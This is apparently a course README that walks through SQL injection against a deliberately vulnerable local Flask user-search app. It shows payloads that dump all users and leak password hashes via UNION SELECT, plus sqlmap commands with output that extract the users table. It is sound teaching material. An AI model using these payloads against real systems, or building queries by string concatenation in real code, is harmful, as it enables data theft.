# Example: User Search - SQL Injection Attack

In this example, we implement a simple Flask web application with a search
page that looks up a user by name in an SQLite database.

The SQL query is built using **string concatenation**, which makes the
application vulnerable to SQL injection. This is done on purpose to
demonstrate the attack. Never build SQL queries this way in production code.

## Start the Service

We start the web application from the command line:
```
$ python search_app.py
```

Then we open the search page in a browser:
```
http://localhost:8080/
```

## Search for a User

When we enter the username `homer` into the search field, the application
runs the following query:
```sql
SELECT id, username, email FROM users WHERE username = 'homer'
```

and displays the matching user:

| id | username | email                         |
|----|----------|-------------------------------|
| 1  | homer    | homer.simpson@springfield.com |

If we search for a username that does not exist (e.g. `moe`), the
application shows the message `User not found`.

## SQL Injection Attack

Because the query is built by concatenating the user input, an attacker can
change the meaning of the query.

### Dump all users

When we enter the following text into the search field:
```
' OR '1'='1
```

the resulting query becomes:
```sql
SELECT id, username, email FROM users WHERE username = '' OR '1'='1'
```

The condition `'1'='1'` is always true, so the application returns **all**
users instead of a single one:

| id | username | email                         |
|----|----------|-------------------------------|
| 1  | homer    | homer.simpson@springfield.com |
| 2  | marge    | marge.simpson@springfield.com |

### Leak the password hashes

With a `UNION SELECT` we can read columns that the page was never meant to
show. When we enter:
```
nobody' UNION SELECT id, username, password FROM users --
```

the resulting query becomes:
```sql
SELECT id, username, email FROM users
WHERE username = 'nobody' UNION SELECT id, username, password FROM users --'
```

The first part matches no user, but the injected `UNION SELECT` adds the
`password` column into the result. The password hashes are now displayed in
the `email` column:

| id | username | email                                                            |
|----|----------|------------------------------------------------------------------|
| 1  | homer    | 2aaab795b3836904f82efc6ca2285d927aed75206214e1da383418eb90c9052f |
| 2  | marge    | b4b811fa40505329ae871e52f03527c3720c9af7fb8607819658535c5484c41e |

## Attack the Service with SQLMap

We can use `sqlmap` to find out if the service is vulnerable to SQL
injection. Because the search form uses a POST request, we pass the form
data with the `--data` option.

_Example:_ Fingerprint the database
```bash
$ sqlmap -u "http://localhost:8080/" --data="username=homer" --batch

sqlmap identified the following injection point(s) with a total of 41 HTTP(s) requests:
---
Parameter: username (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: username=homer' AND 7622=7622 AND 'tXTV'='tXTV

    Type: time-based blind
    Title: SQLite > 2.0 AND time-based blind (heavy query)
    Payload: username=homer' AND 7340=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2)))) AND 'jfVP'='jfVP

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: username=homer' UNION ALL SELECT NULL,...,NULL-- eiVU
---
[INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
```

_Example:_ List the tables
```bash
$ sqlmap -u "http://localhost:8080/" --data="username=homer" --batch --tables

[2 tables]
+-----------------+
| sqlite_sequence |
| users           |
+-----------------+
```

_Example:_ Extract the database content
```bash
$ sqlmap -u "http://localhost:8080/" --data="username=homer" --batch --dump -T users

Table: users
[2 entries]
+----+-------------------------------+------------------------------------------------------------------+----------+
| id | email                         | password                                                         | username |
+----+-------------------------------+------------------------------------------------------------------+----------+
| 1  | homer.simpson@springfield.com | 2aaab795b3836904f82efc6ca2285d927aed75206214e1da383418eb90c9052f | homer    |
| 2  | marge.simpson@springfield.com | b4b811fa40505329ae871e52f03527c3720c9af7fb8607819658535c5484c41e | marge    |
+----+-------------------------------+------------------------------------------------------------------+----------+
```

*Egon Teiniker, 2020-2026, GPL v3.0*
